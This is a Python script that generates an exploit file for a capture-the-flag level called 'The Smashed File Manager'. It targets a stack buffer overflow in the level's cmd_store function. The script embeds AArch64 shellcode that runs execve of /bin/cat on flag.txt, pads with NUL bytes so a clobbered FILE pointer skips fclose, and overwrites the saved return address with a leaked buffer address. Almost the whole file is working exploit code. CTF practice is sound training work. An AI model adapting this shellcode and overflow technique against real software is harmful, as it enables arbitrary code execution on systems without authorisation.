#!/usr/bin/env python3
"""
ARKX DEFCON D1 — "The Smashed File Manager" exploit generator.

Usage:
    python3 pwn.py 0xfffffffff7d8            # leaked address from the level's own output
    python3 pwn.py 0xfffffffff7d8 out.bin    # custom output filename

Then upload the produced file to the level and `store` it under any name.

Bug: cmd_store() does  fread(sp+0x138, 1, <file size>, f)  with no bound check,
     inside a 0x360-byte frame. main()'s saved return address sits at sp+0x368.
     Binary has no stack canary, no NX, no PIE, and debug_info reports ASLR off;
     cmd_store also printf()s the buffer address each run. Every mitigation is off.
"""
import struct
import sys

# execve("/bin/cat", ["/bin/cat", "flag.txt"], NULL) — AArch64, Linux svc #0.
# Built with:  clang --target=aarch64-linux-gnu -c sc.s   (Linux/WSL)
#          or: clang -c -arch arm64 sc.s                  (macOS arm64)
SHELLCODE = b"".join(
    struct.pack("<I", w)
    for w in (
        0x10000140,  # adr  x0, path          -> "/bin/cat"
        0x30000169,  # adr  x9, arg1          -> "flag.txt"
        0xD10083FF,  # sub  sp, sp, #32       -> scratch for argv[]
        0xF90003E0,  # str  x0, [sp]          -> argv[0]
        0xF90007E9,  # str  x9, [sp, #8]      -> argv[1]
        0xF9000BFF,  # str  xzr, [sp, #16]    -> argv[2] = NULL
        0x910003E1,  # mov  x1, sp            -> argv
        0xAA1F03E2,  # mov  x2, xzr           -> envp = NULL
        0xD2801BA8,  # mov  x8, #221          -> __NR_execve
        0xD4000001,  # svc  #0
    )
) + b"/bin/cat\x00" + b"flag.txt\x00"

# 0x368 (main's saved LR, from cmd_store's frame) - 0x138 (read buffer) = 560
OFFSET = 560


def build(buf_addr: int) -> bytes:
    if len(SHELLCODE) > OFFSET:
        raise SystemExit(f"shellcode too long: {len(SHELLCODE)} > {OFFSET}")
    # Pad with NUL, NOT 'A'. The FILE* `stream` lives above the buffer and gets
    # clobbered on the way to the return address. cmd_store guards with
    # `if (stream) fclose(stream)`, so zeroing it makes fclose be skipped.
    # 'A' padding => fclose(0x4141414141414141) => SIGSEGV before we ever return.
    padding = b"\x00" * (OFFSET - len(SHELLCODE))
    return SHELLCODE + padding + struct.pack("<Q", buf_addr)


def main() -> None:
    if len(sys.argv) < 2:
        raise SystemExit(__doc__)
    addr = int(sys.argv[1], 16)
    out = sys.argv[2] if len(sys.argv) > 2 else "exploit.bin"
    payload = build(addr)
    with open(out, "wb") as fh:
        fh.write(payload)
    print(f"shellcode : {len(SHELLCODE)} bytes")
    print(f"padding   : {OFFSET - len(SHELLCODE)} NUL bytes")
    print(f"ret addr  : {addr:#x}")
    print(f"wrote     : {out} ({len(payload)} bytes)")


if __name__ == "__main__":
    main()
